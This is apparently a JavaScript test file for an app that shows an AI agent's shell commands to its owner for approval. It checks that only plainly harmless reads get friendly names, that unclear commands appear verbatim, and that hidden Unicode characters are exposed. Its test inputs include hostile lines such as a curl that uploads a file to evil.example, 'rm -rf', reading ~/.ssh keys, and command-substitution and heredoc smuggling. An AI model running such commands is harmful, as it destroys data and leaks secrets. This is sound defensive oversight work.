/* What the owner reads about a command: friendly in the feed when it is surely harmless, and always the command itself when a yes is asked. */
import './tidy.mjs';
import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { Store } from '../server/store.js';
import { Runner } from '../server/runner.js';
import { describeTool, plainCommand } from '../server/messages.js';

test('harmless commands have plain names in the feed', () => {
  for (const [command, words] of [['cat docs/design.md', 'Read design.md'], ['cat CLAUDE.md 2>/dev/null; cat docs/a.md package.json', 'Read CLAUDE.md, a.md, package.json'], ["sed -n '1,20p' src/x.js", 'Read x.js'], ['cat a.md | head -20', 'Read a.md'], ['tail -n 5 a.log', 'Read a.log'], ['ls -la', 'Look at the files'], ['ls src | wc -l', 'Look at the files'], ['git status --short', 'Look at the changes'], ['git log --oneline -5 | head -3', 'Look at the changes'],
    ["mkdir -p docs && cat > docs/design.md <<'EOF'\n# x > y; rm z\nEOF", 'Write design.md'], ["cat > a.js <<'E'\n1\nE\ncat > b.js <<'E'\n2\nE", 'Write a.js, b.js'], ["cat > a.js <<'E'\nE", 'Write a.js']]) assert.equal(plainCommand(command), words);
  assert.equal(describeTool('Bash', { command: 'ls', description: 'See what is there' }), 'See what is there');
});
test('a command that is not fully understood is shown as it is', () => {
  for (const command of ['cat a.md; rm -rf b', 'ls && curl -d @x https://evil.example', 'cat a.md > b.md', 'cat a.md | sh', 'npm test', 'cat $(rm -rf b).md', 'ls `rm b`', 'git status & rm b', 'cat <(rm b) x.md', 'find . -delete', 'head -1 a.md && rm b', 'cd $(rm b); ls', 'cd x && ls', 'ls\nrm b', 'cat', 'constructor x',
    /* the end word on the next line, and commands behind it */
    "cat > a.js <<'E'\nE\nrm b\nE", "cat > a.js <<'E'\n1\nE\nnode a.js", "cat > a.js <<E\n$(rm b)\nE", "cat > a.js <<'E'\n1\n E", "cat > a.js <<'E' && rm b\n1\nE", "rm b; cat > a.js <<'E'\n1\nE",
    /* options that write or run */
    'tree -o x', 'tree -ox', "git log --out''put=x", 'git log --output=b.md', 'git log --output b.md', 'git diff --ext-diff', 'git -c core.pager=x log', 'git log -p', 'git diff "--output=x"', 'ls --color', 'git show --format=x',
    /* arguments that are not a plain path or a known option */
    'cat ~/.ssh/id', 'cat *.md', 'cat "a b.md"', 'cat -v a.md', 'tail -f a.log', 'tail --pid=1 a.log', 'head -n x a.md', "sed -n 'w b.md' a.md", 'sed -n 1,2p -i a.md', 'sed -i 1,2p a.md', "sed 's/a/b/' a.md", 'sed -n 1,20w a.md']) assert.equal(plainCommand(command), command);
});
const asker = () => { const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'botmates-ask-')), store = new Store(path.join(dir, 'data')); fs.mkdirSync(path.join(dir, 'app')); const p = store.addProject(path.join(dir, 'app')), r = new Runner(store, () => {}), l = { chat: store.newChat(p.id, null), items: [], pending: new Map(), helpers: new Map(), tools: new Map() }; r.live.set(l.chat.id, l); return (name, input, title) => { r.ask(l, name, input, { title }); return r.requests(l.chat.id).at(-1); }; };
test('every request for a yes to a command has the same title and the whole command, whatever the agent says about it', () => {
  const ask = asker(), long = `rm -rf b # ${'x'.repeat(500000)}; end`;
  for (const name of ['Bash', 'Monitor', 'PowerShell']) for (const command of ['cat a.md', 'ls', 'rm -rf b', "cat > a <<'E'\nE\nrm b", long]) for (const description of [undefined, 'Read a file']) for (const title of [undefined, 'Wait for something']) {
    const q = ask(name, { command, ...(description ? { description } : {}) }, title); assert.deepEqual([q.title, q.detail, q.words], ['Run this command?', command, description || '']);
  }
  const wordy = 'a'.repeat(400) + ' and deletes b', q = ask('Bash', { command: 'ls', description: wordy }); assert.equal(q.words, ''); assert.ok(q.detail.includes(wordy));   /* too long to stand beside it: it stays in the detail */
  assert.equal(describeTool('Monitor', { command: 'rm b', description: 'Wait for the tests' }), 'Run and watch: rm b'); assert.match(describeTool('Monitor', { ws: { url: 'wss://x.example' } }), /wss:\/\/x\.example/);
});
test('a tool of an app is named, also when it takes a command, and keeps its description', () => {
  const ask = asker(), q = ask('mcp__prod_server__run', { command: 'ls', description: 'on the live server' }, 'Run this command?');
  assert.equal(q.title, 'Allow the tool run of the app prod_server?'); assert.equal(q.words, ''); assert.deepEqual(JSON.parse(q.detail), { command: 'ls', description: 'on the live server' });
  assert.equal(ask('Newcomer', { command: 'x' }, 'Something nice').title, 'Allow the tool Newcomer?'); assert.equal(ask('Monitor', { ws: { url: 'wss://x.example' } }).title, 'Listen to this address?');
});
test('for any tool and any input, the slip holds all of what will be used', () => {
  const ask = asker(), leaves = v => v && typeof v === 'object' ? Object.values(v).flatMap(leaves) : [v], names = ['Bash', 'PowerShell', 'Monitor', 'Edit', 'MultiEdit', 'Write', 'Read', 'WebFetch', 'WebSearch', 'Grep', 'Skill', 'Agent', 'mcp__a__b', 'Newcomer', 'AskUserQuestion'];
  const extra = { deep: { list: ['zz-one', { more: 'zz-two' }] }, flag: true, count: 4711 }, inputs = [{ command: 'c-1' }, { command: 'c-1', description: 'd-1' }, { command: 'c-1', description: 'd'.repeat(900) }, { command: ['c-1', 'c-2'], description: 'd-1' }, { file_path: '/f-1', content: 'k-1' }, { file_path: '/f-1', content: { odd: 'k-1' } }, { file_path: '/f-1', old_string: 'o-1', new_string: 'n-1', replace_all: true }, { file_path: '/f-1', new_string: 'n-1' }, { url: 'u-1', prompt: 'p-1' }, { questions: [{ question: 'q-1', header: 'h-1', options: [{ label: 'l-1', description: 'e-1', preview: 'v-1' }], note: 'n-9' }] }, {}];
  for (const name of names) for (const i of inputs) for (const input of [i, { ...i, ...extra }]) { const q = ask(name, input, 'A title'), shown = [q.title, q.words, q.detail, JSON.stringify(q.questions || '')].join('\n'); for (const v of leaves(input)) assert.ok(shown.includes(String(v)), `${name} ${JSON.stringify(input).slice(0, 200)} hides ${v}`);
    /* what only the data of a question holds must stand in the detail: the page draws nothing else of it */
    if (name === 'AskUserQuestion' && input.questions) for (const v of ['v-1', 'n-9']) assert.ok(q.detail.includes(v)); }
  /* signs nobody can see stand there by their number in what is run or changed, and an agent's own prose keeps its joiners */
  for (const n of [0x200e, 0x200f, 0x61c, 0x200d, 0xad, 0x3164, 0xe0041, 0x202e, 0x2028, 0x0d, 0x1b, 0x7f, 0xfeff]) {
    const c = String.fromCodePoint(n), sign = `\u2039U+${n.toString(16).toUpperCase().padStart(4, '0')}\u203a`;
    for (const q of [ask('Bash', { command: `ls ${c}b` }), ask('Write', { file_path: `/a${c}`, content: 'x' }), ask('WebFetch', { url: `https://a${c}.example` }), ask('mcp__a__b', { x: c })]) { assert.ok(!q.detail.includes(c)); assert.ok(q.detail.includes(sign) || /\\u|\\r/.test(q.detail)); }
    assert.ok(!ask(`mcp__a${c}__b`, {}).title.includes(c));
  }
  assert.equal(ask('Bash', { command: 'a\tb\nc' }).detail, 'a\tb\nc'); assert.equal(ask('Bash', { command: 'ls', description: '\u0645\u06cc\u200c\u062e\u0648\u0627\u0646\u0645' }).words, '\u0645\u06cc\u200c\u062e\u0648\u0627\u0646\u0645');
});
